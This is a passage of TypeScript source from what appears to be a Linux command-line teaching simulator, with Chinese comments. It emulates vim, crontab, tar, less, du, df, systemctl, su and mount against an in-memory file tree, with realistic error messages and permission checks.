          // 真机就是这样：把错的行号 + 字段名打出来，编辑器不关，让你改完再 :wq
          return result(state, [
            ...bad.slice(0, 3).map((b) => err(`"${filePath}":${b.line}: ${b.error}`)),
            err("errors in crontab file, can't install."),
          ], `计划表第 ${bad[0].line} 行的时间字段写错了（${bad[0].error}），改掉再 :wq`, "services", "vim-write");
        }
        if (cmd === ":w") {
          // 真机 crontab -e 里 :w 只是把缓冲区存进临时文件，「装进计划表」永远是离开编辑器那一刻
          const bufLines = (state.vimBuffer ?? "").split("\n").length;
          return result(state, [
            { text: `"${filePath}" ${bufLines}L, ${(state.vimBuffer ?? "").length}C written`, tone: "success" },
            warn("(not installed yet — leave the editor with :wq to install this crontab)"),
          ], "计划表还没安装（真机上装进去的是 :wq 那一刻）", "services", "vim-write");
        }
        const owner = state.users?.[targetName] || user;
        makeFile(root, filePath, state.vimBuffer ?? "", owner.name, owner.groups[0] || owner.name, 0o600);
        state.vimTarget = undefined;
        state.vimBuffer = undefined;
        state.vimUser = undefined;
        state.vimKind = undefined;
        state.crontabUser = undefined;
        const taskLines = crontabTasks(getNode(root, filePath, home)?.content || "").length;
        return result(state, [ok("crontab: installing new crontab")], `把 ${targetName} 的计划表装好了（现在 ${taskLines} 条任务）`, "services", "crontab-install");
      }
      // 写盘用「开这个编辑会话的身份」：sudo vim 打开的就是 root，普通 vim 就是自己
      const vimUser = state.users?.[state.vimUser || ""] || user;
      const parentProbe = probeParentWritable(root, filePath, vimUser);
      if (parentProbe.error === "denied") return result(state, [err(`"${name}" E212: Can't open file for writing`)], "没有写权限，保存失败", "permissions", "error");
      // 真实写入：缓冲区里有敲过的内容就写它（空 = 只想退出，保持原内容），新建文件且没敲内容给个占位正文
      const existing = getNode(root, filePath, home);
      const typed = state.vimBuffer ?? "";
      const written = typed.length > 0 ? typed : existing?.content || (existing ? "" : "Created with vim on this server.\n");
      makeFile(root, filePath, written, vimUser.name, vimUser.groups[0] || vimUser.name, 0o644);
      const lineCount = written.split("\n").length;
      if (cmd === ":w") {
        // :w 只保存不退出：vim 还开着，所以给独立的 action，界面别把编辑会话关掉
        return result(state, [{ text: `"${name}" ${lineCount}L, ${written.length}C written`, tone: "success" }], `用 :w 保存了 ${name}（vim 还开着，:wq 保存并退出）`, "file", "vim-write");
      }
      state.vimTarget = undefined;
      state.vimBuffer = undefined;
      state.vimUser = undefined;
      return result(state, [{ text: `"${name}" ${lineCount}L, ${written.length}C written`, tone: "success" }], "用 :wq 保存退出了 vim，你敲的内容已经写进文件", "file", "vim-save");
    }
    state.vimTarget = undefined;
    state.vimBuffer = undefined;
    state.vimUser = undefined;
    state.vimKind = undefined;
    state.crontabUser = undefined;
    return result(state, [], discard ? "不保存直接退出了 vim（:q!）" : "退出了 vim（:q）", "file", "vim-quit");
  }

  // ── less/more：真分页器（打开之后键盘归它，见 pagerKey） ──
  if (cmd === "less" || cmd === "more") {
    const filePath = args.find(a => !a.startsWith("-")) || "";
    if (!filePath) return result(state, [err(`${cmd}: missing file operand`)], "缺少文件参数", "terminal", "error");
    const resolvedPath = resolvePath(state.cwd, filePath, home);
    const res = probe(root, resolvedPath, effectiveUser, "file", home);
    if (res.error === "missing") return result(state, [linuxError(cmd, filePath, "missing")], "文件不存在", "file", "error");
    if (res.error === "notfile") return result(state, [err(`"${filePath}" is a directory`)], "是目录不是文件", "file", "error");
    if (res.error === "denied") return result(state, [linuxError(cmd, filePath, "denied")], "权限不足", "permissions", "error");
    // 内容在打开那一刻读进来（真机是边看边读，教学上看不出区别），权限也就只校验这一次
    const lines = fileLines(res.node!.content || "");
    state.pagerSession = { cmd, path: resolvedPath, lines, top: 0, hits: [], hitIndex: 0 };
    // 换一个文件看就是换一段操作记录：账本从这里重新记
    state.pagerLog = { opened: resolvedPath, cmd, pagedDown: 0, pagedUp: 0, nextMatch: 0, searched: [] };
    return result(state, pagerScreen(state), `${cmd} 打开了 ${filePath}（空格翻页 · / 搜索 · q 退出）`, "file", "less");
  }

  // ── tar ──
  if (cmd === "tar") {
    // tar 的短选项在真机上能合并也能拆开：-zcvf / -czvf / -cvzf / -c -v -f 是同一件事。
    // 所以先把每个短选项字母收进一个集合，再按字母办事（c 打包 / x 解包 / t 列表 / z 压缩 / v 说话 / f 归档名）
    const tarLetters = new Set(args.filter(a => /^-[a-zA-Z]+$/.test(a)).flatMap(a => a.slice(1).split("")));
    const t = (letter: string) => tarLetters.has(letter);
    const cIdx = args.indexOf("-C");
    const tarTarget = cIdx >= 0 ? args[cIdx + 1] || "" : "";
    const tarOperands = args.filter(a => !a.startsWith("-"));
    const looksArchive = (s: string) => /\.(tar|tar\.gz|tgz|tar\.bz2|tar\.xz)$/i.test(s);
    // -f 后面那个词就是归档文件名；真机靠位置识别，这里取「看起来像归档」的第一个
    const archiveArg = tarOperands.find(looksArchive) || (t("f") ? tarOperands[0] || "" : "");
    const memberArgs = tarOperands.filter(a => a !== archiveArg && a !== tarTarget);
    const noArchive = () =>
      result(state, [err("tar: Refusing to write archive contents to terminal (missing -f option ?)"), warn("tar: Error is not recoverable: exiting now")], "没说要哪个归档文件（缺 -f）", "terminal", "error");
    /** 归档里记的成员清单（存的格式是 [tar archive] + 每行一个成员路径） */
    const tarMembers = (content: string) => fileLines(content).filter(l => !l.startsWith("[tar"));
    /** 归档里成员的类型和体积，供 -tv 打明细用（payload 的 key 不带开头的斜杠） */
    const payloadIndex = (payload?: FsNode) => {
      const index = new Map<string, { size: number; dir: boolean }>();
      const walk = (node: FsNode, path: string) => {
        index.set(path, { size: node.size || 0, dir: node.type === "dir" });
        if (node.children) for (const [name, child] of node.children) walk(child, `${path}/${name}`);
      };
      if (payload?.children) for (const [rel, node] of payload.children) walk(node, rel);
      return index;
    };
    /** 读一个归档文件节点，把它「像不像 tar / 是不是 gzip」的结论一起带回来 */
    const openArchive = (name: string): { error?: CommandResult; node?: FsNode; content?: string } => {
      const resolved = resolvePath(state.cwd, name, home);
      const res = probe(root, resolved, effectiveUser, "file", home);
      if (res.error === "missing") return { error: result(state, [err(`tar: ${name}: Cannot open: No such file or directory`), warn("tar: Exiting with failure status due to previous errors")], "归档不存在", "filesystem", "error") };
      if (res.error === "denied") return { error: result(state, [err(`tar: ${name}: Cannot open: Permission denied`), warn("tar: Exiting with failure status due to previous errors")], "归档没有读权限", "permissions", "error") };
      if (res.error === "notfile") return { error: result(state, [err(`tar: ${name}: Cannot open: Is a directory`), warn("tar: Exiting with failure status due to previous errors")], "这是目录不是归档", "filesystem", "error") };
      const node = res.node!;
      const content = node.content || "";
      const isTar = content.startsWith("[tar");
      const isGzip = content.startsWith("[tar.gz");
      // 拿 -z 去开一个没压缩的包，真机报的就是 gzip 的这句话
      if (t("z") && isTar && !isGzip) {
        return { error: result(state, [err("gzip: stdin: not in gzip format"), err("tar: Child returned status 1"), err("tar: Error is not recoverable: exiting now")], "这个包不是 gzip 压的（打包时没加 -z）", "filesystem", "error") };
      }
      if (!isTar) {
        return { error: t("z")
          ? result(state, [err("gzip: stdin: not in gzip format"), err("tar: Child returned status 1"), err("tar: Error is not recoverable: exiting now")], "这不是 gzip 压缩包", "filesystem", "error")
          : result(state, [err("tar: This does not look like a tar archive"), err("tar: Exiting with failure status due to previous errors")], "这不是 tar 归档文件", "filesystem", "error") };
      }
      return { node, content };
    };

    // ── 打包：tar -cf / tar -zcf / tar -zcvf ──
    if (t("c")) {
      if (!t("f") || !archiveArg) return noArchive();
      if (!memberArgs.length) {
        return result(state, [err("tar: Cowardly refusing to create an empty archive"), { text: "Try 'tar --help' or 'tar --usage' for more information." }], "没给要打包的文件", "terminal", "error");
      }
      const resolvedArchive = resolvePath(state.cwd, archiveArg, home);
      const dstProbe = probeParentWritable(root, resolvedArchive, effectiveUser);
      if (dstProbe.error === "missing") return result(state, [err(`tar: ${archiveArg}: Cannot open: No such file or directory`), warn("tar: Exiting with failure status due to previous errors")], "归档要放的目录不存在", "filesystem", "error");
      if (dstProbe.error === "denied") return result(state, [err(`tar: ${archiveArg}: Cannot open: Permission denied`), warn("tar: Exiting with failure status due to previous errors")], "目标目录不可写", "permissions", "error");
      // 成员逐个查一遍：真机是「有一个读不了就整条命令失败」
      const members: { arg: string; node: FsNode }[] = [];
      for (const member of memberArgs) {
        const srcRes = probe(root, resolvePath(state.cwd, member, home), effectiveUser, "read", home);
        if (srcRes.error === "missing") return result(state, [err(`tar: ${member}: Cannot stat: No such file or directory`), warn("tar: Exiting with failure status due to previous errors")], "源文件不存在", "filesystem", "error");
        if (srcRes.error === "denied") return result(state, [err(`tar: ${member}: Cannot open: Permission denied`), warn("tar: Exiting with failure status due to previous errors")], "源文件没有读权限", "permissions", "error");
        members.push({ arg: member, node: srcRes.node! });
      }
      // 归档里装了什么：真机 tar -tf 列的就是这些名字（目录连同里面的东西一起进去）
      const entries: { path: string; bytes: number }[] = [];
      const walkTar = (node: FsNode, path: string) => {
        entries.push({ path, bytes: node.type === "dir" ? 0 : node.size || 0 });
        if (node.type === "dir" && node.children) for (const [name, child] of node.children) walkTar(child, `${path === "/" ? "" : path}/${name}`);
      };
      for (const m of members) walkTar(m.node, m.arg.replace(/\/+$/, "") || "/");
      const payloadBytes = entries.reduce((sum, e) => sum + e.bytes, 0);
      // 归档体积 = 内容 + tar 自己的块开销（每个成员一个 512 字节文件头）；-z 再按 gzip 的压缩比缩水
      const rawSize = Math.ceil(payloadBytes / 512) * 512 + 512 * (entries.length + 1) + 1024;
      const archiveSize = t("z") ? Math.max(512, Math.round(rawSize * TAR_GZIP_RATIO)) : rawSize;
      const marker = t("z") ? "[tar.gz archive]" : "[tar archive]";
      const archiveNode = makeFile(root, resolvedArchive, `${marker}\n${entries.map(e => e.path).join("\n")}`, effectiveUser.name, effectiveUser.groups[0] || effectiveUser.name, 0o644);
      if (archiveNode) {
        archiveNode.size = archiveSize;
        // 归档里真正存着的东西挂在节点上：改名 / 复制都不会丢，解压时靠它还原来
        const box: FsNode = { name: "", type: "dir", owner: archiveNode.owner, group: archiveNode.group, mode: 0o755, size: 0, modified: new Date(), children: new Map() };
        for (const m of members) box.children!.set(m.arg.replace(/^\/+/, "") || m.node.name, copyNode(m.node, m.node.name));
        archiveNode.payload = box;
      }
      state.env = { ...(state.env || vars), TAR_LAST: resolvedArchive, TAR_LIST: entries.map(e => e.path).join("\n") };
      // -v 才逐行报成员名；不加 -v 的真机 tar 一个字都不打（这就是 -v 存在的意义）
      const created = t("v") ? entries.map(e => ({ text: e.path })) : [];
      return result(state, created, `打包${t("z") ? "压缩" : ""}为 ${archiveArg}（${entries.length} 项，${formatSize(archiveSize, true)}）`, "filesystem", "tar-create");
    }

    // ── 解包：tar -xf / tar -zxvf / tar -xzf -C 目标目录 ──
    if (t("x")) {
      if (!archiveArg) return noArchive();
      const opened = openArchive(archiveArg);
      if (opened.error) return opened.error;
      const archive = opened.node!;
      const destPath = tarTarget ? resolvePath(state.cwd, tarTarget, home) : state.cwd;
      const destRes = probe(root, destPath, effectiveUser, "write", home);
      if (destRes.error === "missing") return result(state, [err(`tar: ${tarTarget}: Cannot chdir: No such file or directory`), warn("tar: Exiting with failure status due to previous errors")], "解压目标不存在", "filesystem", "error");
      if (destRes.error === "denied") return result(state, [err(`tar: ${tarTarget}: Cannot chdir: Permission denied`), warn("tar: Exiting with failure status due to previous errors")], "解压目标不可写", "permissions", "error");
      const owner = effectiveUser.name;
      const group = effectiveUser.groups[0] || owner;
      const retag = (node: FsNode) => {
        node.owner = owner;
        node.group = group;
        if (node.children) for (const child of node.children.values()) retag(child);
      };
      const countEntries = (node: FsNode): number =>
        1 + (node.children ? Array.from(node.children.values()).reduce((sum, c) => sum + countEntries(c), 0) : 0);
      // 真机解压出来的东西归当前用户；顺序、权限都按归档里记的还原
      let restored = 0;
      const payload = archive.payload;
      if (payload?.children) {
        for (const [rel, node] of payload.children) {
          const copy = copyNode(node, node.name);
          retag(copy);
          const targetPath = resolvePath(destPath, rel, home);
          makeDirs(root, dirname(targetPath), owner, group, 0o755);
          if (setNode(root, targetPath, copy)) restored += countEntries(copy);
        }
      }
      const listed = tarMembers(opened.content || "");
      const shown = t("v") ? listed.map(text => ({ text })) : [];
      return result(state, shown, `解压了 ${archiveArg} 到 ${pathToDisplay(destPath, home)}${restored > 0 ? `，还原了 ${restored} 项` : ""}`, "filesystem", "tar-extract");
    }

    // ── 只看内容不落地：tar -tf / tar -tvf / tar -tzf ──
    if (t("t")) {
      if (!archiveArg) return noArchive();
      const opened = openArchive(archiveArg);
      if (opened.error) return opened.error;
      const names = tarMembers(opened.content || "");
      // -tvf 是真机的「明细模式」：权限、属主、体积、时间、名字
      if (t("v")) {
        const index = payloadIndex(opened.node!.payload);
        const rows = names.map(name => {
          const meta = index.get(name) ?? index.get(name.replace(/^\/+/, "")) ?? { size: 0, dir: false };
          const perm = meta.dir ? "drwxr-xr-x" : "-rw-r--r--";
          return `${perm} ${effectiveUser.name}/${effectiveUser.groups[0] || effectiveUser.name} ${String(meta.size).padStart(8)} ${formatLsDate(new Date())} ${name}`;
        });
        return result(state, rows.map(text => ({ text })), `带明细列出了 ${archiveArg}（${rows.length} 项）`, "filesystem", "tar-list");
      }
      return result(state, names.map(text => ({ text })), `查看了 ${archiveArg} 的内容清单（${names.length} 项）`, "filesystem", "tar-list");
    }

    // 真机 tar 不知道你要干嘛时的原话
    return result(state, [
      err("tar: You must specify one of the '-Acdtrux', '--delete' or '--test-label' options"),
      { text: "Try 'tar --help' or 'tar --usage' for more information." },
    ], "命令未识别", "terminal", "error");
  }

  // ── ps ──
  if (cmd === "ps") {
    const byCpu = args.some((a) => /--sort=-?%?cpu/.test(a));
    const byMem = args.some((a) => /--sort=-?%?mem/.test(a));
    let procs = getProcessList(state.services || {});
    if (byCpu) procs = [...procs].sort((a, b) => Number(b.cpu) - Number(a.cpu));
    else if (byMem) procs = [...procs].sort((a, b) => Number(b.mem) - Number(a.mem));
    const note = byCpu ? "（按 CPU 占用从高到低排序）" : byMem ? "（按内存占用从高到低排序）" : "";
    return result(state, [{ text: formatProcessTable(procs) }], `查看了当前进程和 PID${note}`, "processes", "ps");
  }

  // ── top ──
  if (cmd === "top") {
    const fullCmd = hasFlag("-c");
    const procs = getProcessList(state.services || {});
    return result(state, [
      { text: formatTopOutput(procs, state.services || {}, fullCmd) },
      { text: "q to quit · Shift+P sort by CPU · Shift+M sort by memory · -c shows the full command line", tone: "warn" },
    ], "打开了进程仪表盘", "processes", "top");
  }

  // ── du：目录/文件到底占了多少空间（默认按 1K 块报数，-h 才换成 K/M/G） ──
  if (cmd === "du") {
    const human = hasFlag("-h");
    const summaryOnly = hasFlag("-s");
    const allFiles = hasFlag("-a");
    // --max-depth=N 和 -d N 是一个意思：只看前 N 层
    const depthMatch = /(?:--max-depth=|-d\s*)(\d+)/.exec(args.join(" "));
    const maxDepth = depthMatch ? Number(depthMatch[1]) : Infinity;
    const duTargets = args.filter(a => !a.startsWith("-") && !/^\d+$/.test(a));
    const targets = duTargets.length ? duTargets : ["."];
    // 真机 du 报的是「占了多少个 1K 块」：每个文件按 4K 对齐分配，目录自己也算一个 4K 块
    const blocks = (bytes: number) => Math.max(1, Math.ceil((bytes || 0) / 4096)) * 4096;
    const label = (bytes: number) => (human ? formatSize(bytes, true) : String(Math.round(bytes / 1024)));
    const rows: ShellLine[] = [];
    /** 自下而上累加：孩子先报，自己最后报 —— 真机 du 的输出顺序就是这么来的 */
    const duWalk = (node: FsNode, display: string, depth: number, denied: string[]): number => {
      let total = node.type === "dir" ? blocks(node.size || 4096) : blocks(node.size || 0);
      if (node.type === "dir" && node.children) {
        if (effectiveUser.uid !== 0 && (!access(node, effectiveUser, "read") || !access(node, effectiveUser, "enter"))) {
          denied.push(display);
          return total;
        }
        for (const [name, child] of node.children) {
          const childDisplay = display === "/" ? `/${name}` : `${display.replace(/\/+$/, "")}/${name}`;
          const childTotal = duWalk(child, childDisplay, depth + 1, denied);
          total += childTotal;
          const wanted = child.type === "dir" ? depth + 1 <= maxDepth : allFiles && depth + 1 <= maxDepth;
          if (wanted && !summaryOnly) rows.push({ text: `${label(childTotal)}\t${childDisplay}` });
        }
      }
      return total;
    };
    for (const target of targets) {
      const probeRes = probe(root, resolvePath(state.cwd, target, home), effectiveUser, null, home);
      if (probeRes.error === "missing") {
        rows.push({ text: `du: cannot access '${target}': No such file or directory`, tone: "error" });
        continue;
      }
      const denied: string[] = [];
      const total = duWalk(probeRes.node!, target, 0, denied);
      for (const d of denied) rows.push({ text: `du: cannot read directory '${d}': Permission denied`, tone: "warn" });
      rows.push({ text: `${label(total)}\t${target}` });
    }
    const duAction = summaryOnly ? "du-summary" : "du";
    const tailNote = summaryOnly ? "（-s：只看总数）" : human ? "（-h：按 K/M/G 显示）" : "（按 1K 块）";
    return result(state, rows, `统计了占用空间${tailNote}`, "disk", duAction);
  }

  // ── df ──
  if (cmd === "df") {
    const mounts = state.mounts || DEFAULT_MOUNTS;
    const human = hasFlag("-h");
    // 挂载表里记的是 "200G" 这种给人看的字符串；不带 -h 时真机打的是 1K 块（209715200），
    // 所以先把字符串还原成 KB 再打 —— df 和 df -h 是同一份数据的两种面孔
    const sizeToKb = (text?: string): number => {
      const m = /^([\d.]+)\s*([KMGTP])?$/i.exec((text || "").trim());
      if (!m) return 0;
      const unit = (m[2] || "K").toUpperCase();
      const scale: Record<string, number> = { K: 1, M: 1024, G: 1024 * 1024, T: 1024 * 1024 * 1024, P: 1024 * 1024 * 1024 * 1024 };
      return Math.round(Number(m[1]) * scale[unit]);
    };
    const lines = Object.entries(mounts).map(([mp, m]) => human
      ? `${m.device.padEnd(15)} ${(m.size || "-").padEnd(6)} ${(m.used || "-").padEnd(6)} ${(m.avail || "-").padEnd(6)} ${(m.usePercent || "-").padEnd(5)} ${mp}`
      : `${m.device.padEnd(15)} ${String(sizeToKb(m.size)).padStart(9)} ${String(sizeToKb(m.used)).padStart(9)} ${String(sizeToKb(m.avail)).padStart(9)} ${(m.usePercent || "-").padEnd(5)} ${mp}`);
    const header = human
      ? "Filesystem      Size  Used Avail Use% Mounted on"
      : "Filesystem     1K-blocks      Used Available Use% Mounted on";
    return result(state, [{ text: `${header}\n${lines.join("\n")}` }], `检查了磁盘空间和挂载点${human ? "（-h 人类可读）" : "（1K 块）"}`, "disk", "df");
  }

  // ── systemctl ──
  if (cmd === "systemctl") {
    const service = (args.find(a => !["start", "stop", "restart", "status", "enable", "disable", "is-enabled", "cat"].includes(a)) || "nginx") as string;
    const op = args[0] || "status";
    if (!isRoot && (op === "start" || op === "stop" || op === "restart" || op === "enable" || op === "disable")) {
      return result(state, [rootRequired("systemctl", `systemctl ${op} ${service}`)], "需要管理员权限（root 或 sudo）", "permissions", "error");
    }
    if (op === "enable") return result(state, [{ text: `Created symlink /etc/systemd/system/multi-user.target.wants/${service}.service → /usr/lib/systemd/system/${service}.service`, tone: "success" }], `设置了 ${service} 开机自启`, "services", "service-enable");
    // is-enabled：只回答「开机自启有没有开」，一个字不多打（脚本里最常用来做判断）
    if (op === "is-enabled") return result(state, [{ text: "enabled" }], `确认了 ${service} 的开机自启状态`, "services", "service-status");
    // cat：把 unit 文件的原文打出来 —— 比 cat 路径更好用的原因见第 53 关
    if (op === "cat") {
      const unitPath = `/usr/lib/systemd/system/${service}.service`;
      const unit = getNode(root, unitPath, home);
      if (!unit) return result(state, [err(`No files found for ${service}.service.`)], "这个服务没有 unit 文件", "services", "error");
      return result(state, [{ text: `# ${unitPath}` }, { text: unit.content || "" }], `看了 ${service}.service 的 unit 文件原文`, "services", "service-status");
    }
    const newStatus = op === "start" || op === "restart" ? "Running" : op === "stop" ? "Stopped" : state.services?.[service] || "Stopped";
    if (op === "start" || op === "stop" || op === "restart") {
      state.services = { ...state.services, [service]: newStatus };
      // 真机 systemctl start/stop/restart 成功时一个字都不打
      return result(state, [], `${newStatus === "Running" ? "启动" : "停止"}了 ${service} 服务`, "services", "service-start");
    }
    return result(state, [{ text: `● ${service}.service\n     Loaded: loaded (/usr/lib/systemd/system/${service}.service; enabled)\n     Active: ${newStatus === "Running" ? "active (running)" : "inactive (dead)"}` }], `查看了 ${service} 服务状态`, "services", "service-status");
  }

  // ── crontab：真读写真校验（计划表就是 /var/spool/cron/crontabs/<用户> 这个文件） ──
  if (cmd === "crontab") {
    const usage = (): CommandResult => result(state, [err("usage: crontab [-u user] file"),
      err("       crontab [-u user] [-l | -r | -e]")], "crontab 的用法要背下来", "terminal", "error");
    // -u 可以出现在任意位置，先把它摘出来
    let targetUser = user.name;
    const rest: string[] = [];
    for (let i = 0; i < args.length; i += 1) {
      if (args[i] === "-u") {
        const name = args[i + 1];
        if (!name) return usage();
        targetUser = name;
        i += 1;
        continue;
      }
      rest.push(args[i]);
    }
    // 真机 crontab 是 setgid 的：改自己的计划表不需要 root；用 -u 指别人就必须是 root
    if (targetUser !== user.name && !isRoot) {
      return result(state, [err("crontab: must be privileged to use -u")], "换别人的计划表要 root（教学提示：sudo crontab -u <用户> -l）", "permissions", "error");
    }
    if (!state.users?.[targetUser]) {
      return result(state, [err(`crontab: user \`${targetUser}' unknown`)], "用户不存在", "identity", "error");
    }
    const path = crontabPath(targetUser);
    const existing = getNode(root, path, home);
    const current = existing?.content || "";
    const op = rest[0];
    const opIsEdit = op === "-e" || op === "-r" || op === "-l";
    if (op && opIsEdit && rest.length > 1) return usage();
    // 一个参数都没有 = 什么都不干（真机打用法、退出码 1）；给了参数又不是 -e/-r/-l
    // 就是 `crontab 文件名` 这种装计划表的写法
    if (!op) return usage();
    if (!opIsEdit) {
      // `crontab 文件名`：把整份文件装成计划表（真机就这么用，脚本化的常见写法）
      const src = resolvePath(state.cwd, rest[0] || "", home);
      const srcNode = getNode(root, src, home);
      if (!srcNode || srcNode.type !== "file") return result(state, [err(`crontab: ${rest[0]}: No such file or directory`)], "要装的计划表文件不存在", "filesystem", "error");
      const bad = crontabErrors(srcNode.content || "");
      if (bad.length) return result(state, [
        err(`"${rest[0]}":${bad[0].line}: ${bad[0].error}`),
        err("errors in crontab file, can't install."),
      ], "计划表里有写错的时间字段，装不进去", "services", "error");
      const owner = state.users[targetUser];
      makeFile(root, path, srcNode.content || "", owner.name, owner.groups[0] || owner.name, 0o600);
      return result(state, [ok("crontab: installing new crontab")], `把 ${rest[0]} 装成了 ${targetUser} 的计划表`, "services", "crontab-install");
    }
    if (op === "-l") {
      // 真机把「没有计划表」打在 stderr 上、退出码 1；这里用 warn 语气，好和「命令敲错了」区分开
      if (!existing) return result(state, [warn(`no crontab for ${targetUser}`)], `${targetUser} 还没有计划表`, "services", "crontab-list");
      // 计划表文件在、但一条任务都没有（任务被删光了）：真机也是一个字都不打 —— 别打空行出来
      const shown = current.replace(/\n+$/, "");
      if (!shown.trim()) return result(state, [], `${targetUser} 的计划表是空的（一条任务都没有）`, "services", "crontab-list");
      // 真机是一行一条任务打在屏幕上；这里同样一行一个 ShellLine，
      // 否则 `lines: 2` 这类断言会把整份计划表当成「一行」
      return result(state, shown.split("\n").map((l) => ({ text: l })), `查看了 ${targetUser} 的计划表`, "services", "crontab-list");
    }
    if (op === "-r") {
      // 真机 crontab -r 删完一个字都不打、也不问一句 —— 误删就是这么来的
      if (existing) deleteNode(root, path);
      // 正开着 vim 改这份计划表时删掉它：编辑会话一并作废，免得 :wq 又把任务写回来
      if (state.vimKind === "crontab" && state.vimTarget === path) {
        state.vimTarget = undefined; state.vimBuffer = undefined; state.vimUser = undefined; state.vimKind = undefined; state.crontabUser = undefined;
      }
      return result(state, [], `删掉了 ${targetUser} 的整份计划表（crontab -r 不确认、不提示）`, "services", "crontab-remove");
    }
    // ── crontab -e：真机打开的就是 vim，走和 vim 完全一样的编辑链路 ──
    state.vimTarget = path;
    state.vimUser = effectiveUser.name;
    state.vimBuffer = current;
    state.vimKind = "crontab";
    state.crontabUser = targetUser;
    const body = current ? current.split("\n") : [];
    const FILLER = 6;
    return result(state, [
      ...body.map((l) => ({ text: l })),
      ...Array.from({ length: Math.max(FILLER - body.length, 1) }, () => ({ text: "~" })),
      { text: current ? `"${path}" ${body.length}L, ${current.length}C` : `"${path}" [New File]`, tone: "info" },
      warn("# m h dom mon dow command   (5 time fields + the command; :wq installs, :q! discards)"),
    ], `打开了 ${targetUser} 的计划表（vim 编辑，:wq 才真正安装）`, "services", "vim");
  }

  // ── su：登录式切换 + 需要密码 ──
  if (cmd === "su") {
    const login = args[0] === "-" || args[0] === "-l" || actual.startsWith("su -");
    const targetUser = args.find((a) => !a.startsWith("-")) || "root";
    const target = state.users?.[targetUser];
    if (!target) return result(state, [err(`su: user ${targetUser} does not exist`)], "用户不存在", "identity", "error");

    const current = state.currentUser || "student";
    if (targetUser === current) {
      return result(state, [info(`su: already running as ${targetUser}`)], "身份没有变化", "identity", "su");
    }

    // root 切换身份不需要密码（真机也是这样）
    if (isRoot) {
      state.suStack = [...(state.suStack || []), current];
      state.originalUser = current;
      state.currentUser = targetUser;
      syncUserEnv(state, login);
      return result(
        state,
        [],
        `从 root 切换到 ${targetUser} 用户${login ? `（登录式：HOME=${target.home}，工作目录也切到那里）` : "（只换身份，目录和 $HOME 不变）"}`,
        "identity",
        "su",
      );
    }

    state.pendingAuth = { kind: "su", target: targetUser, login };
    // 真机 su 只在提示符那里等你输密码，不打印任何说明；这里也一样，
    // 密码提示由输入框的 Password: 前缀呈现
    return result(
      state,
      [],
      `su ${targetUser}：等待输入密码`,
      "identity",
      "auth-required",
    );
  }

  // ── exit / logout：会话栈逐层退回 ──
  if (cmd === "exit" || cmd === "logout") {
    const stack = state.suStack || [];
    if (stack.length > 0) {
      const prevUser = stack[stack.length - 1];
      state.suStack = stack.slice(0, -1);
      state.currentUser = prevUser;
      state.originalUser = prevUser;
      syncUserEnv(state, true);
      // 真机退出登录 shell 时打的是 logout，普通子 shell 静默
      return result(state, [{ text: "logout" }], `退出当前会话，回到 ${prevUser} 用户`, "identity", "exit");
    }
    return result(state, [{ text: "logout" }], "退出了会话（已是最外层）", "terminal", "exit");
  }

  // ── mount/umount ──
  if (cmd === "mount") {
    if (args.includes("-h") || args.includes("--help")) {
      // 照着 util-linux 的 mount --help 摘了常用几行
      return result(state, [
        { text: "Usage:", tone: "normal" },
        { text: " mount [-lhV]" },
        { text: " mount -a [options]" },
        { text: " mount [options] [--source] <source> | [--target] <directory>" },
        { text: " mount [options] <source> <directory>" },
        { text: " mount <operation> <mountpoint> [<target>]" },
        { text: "" },
        { text: "Mount a filesystem." },
        { text: "" },
        { text: "Options:" },
        { text: " -a, --all               mount all filesystems mentioned in fstab" },
        { text: " -l, --show-labels      also show swap and filesystem labels" },
        { text: " -t, --types <list>      limit the set of filesystem types" },
        { text: " -h, --help              display this help" },
        { text: " -V, --version           display version" },
      ], "查看了 mount 的用法说明", "disk", "help");
    }
    if (args.includes("-V") || args.includes("--version")) {
      return result(state, [{ text: "mount from util-linux 2.32.1 (libmount 2.32.1: /etc/fstab)" }], "查看了 mount 版本", "disk", "help");
    }
    if (args.length === 0 || actual === "mount") {
      const mounts = state.mounts || DEFAULT_MOUNTS;
      const lines = Object.entries(mounts).map(([mp, m]) => `${m.device} on ${mp} type ${m.fs} (rw,relatime)`);
      return result(state, [{ text: lines.join("\n"), tone: "normal" }], "查看了当前挂载表", "disk", "mount-list");
    }
    if (!isRoot) {
      return result(state, [rootRequired("mount", "mount " + args.join(" "))], "需要管理员权限（root 或 sudo）", "permissions", "error");
    }
    // 解析：mount [-t 文件系统] <设备> <挂载点>
    const tIdx = args.indexOf("-t");
    const fsType = tIdx >= 0 ? args[tIdx + 1] : undefined;
    const positional = args.filter((a, i) => !a.startsWith("-") && !(tIdx >= 0 && i === tIdx + 1));
    const device = positional[0];
    const mountPoint = positional[1];
    if (!device || !mountPoint) {
      return result(state, [err("mount: bad usage"), { text: "Try 'mount --help' for more information." }], "缺少设备或挂载点", "disk", "error");
    }
    const devNode = getNode(root, device, home);
    if (!devNode) return result(state, [err(`mount: special device ${device} does not exist`)], "设备不存在", "disk", "error");
    const mpNode = getNode(root, mountPoint, home);
    if (!mpNode || mpNode.type !== "dir") return result(state, [err(`mount: mount point ${mountPoint} does not exist`)], "挂载点不存在", "disk", "error");
    if (!state.mounts) state.mounts = { ...DEFAULT_MOUNTS };
    if (state.mounts[mountPoint]) {
      return result(state, [err(`mount: ${mountPoint}: already mounted onto ${state.mounts[mountPoint].device}`)], "该挂载点已被占用", "disk", "error");
    }
    // 设备上原本存着什么？卸载时会存进 state.devices，重新挂载应该原样回来
    const saved = state.devices?.[device];
    const deviceTree: FsNode | null | undefined = saved || (device === "/dev/sdc1" ? buildUsbTree() : null);
    const deviceChildren = deviceTree?.children;
    if (deviceChildren) {
      for (const [name, child] of deviceChildren) mpNode.children?.set(name, child);
    }
    const meta = DEVICE_META[device] || { fs: "ext4", size: "未知", used: "-", avail: "-", usePercent: "-" };
    state.mounts[mountPoint] = {
      device,
      fs: fsType || meta.fs,
      size: meta.size,
      used: meta.used,
      avail: meta.avail,
      usePercent: meta.usePercent,
      mountPoint,
    };
    syncMountsFile(state);
    const listing = deviceChildren ? Array.from(deviceChildren.keys()) : [];
    return result(
      state,
      [],
      `把设备 ${device} 挂载到 ${mountPoint}${listing.length ? `，挂载点的内容变成了设备里的内容（${listing.join("  ")}）` : ""}`,
      "disk",
      "mount",
    );
  }

  if (cmd === "umount") {
    const mountPoint = args.find((a) => !a.startsWith("-"));
    if (!mountPoint) return result(state, [err("umount: bad usage"), { text: "Try 'umount --help' for more information." }], "缺少挂载点", "disk", "error");
    if (!isRoot) {
      return result(state, [rootRequired("umount", `umount ${mountPoint}`)], "需要管理员权限（root 或 sudo）", "permissions", "error");
    }
    if (!state.mounts || !state.mounts[mountPoint]) {
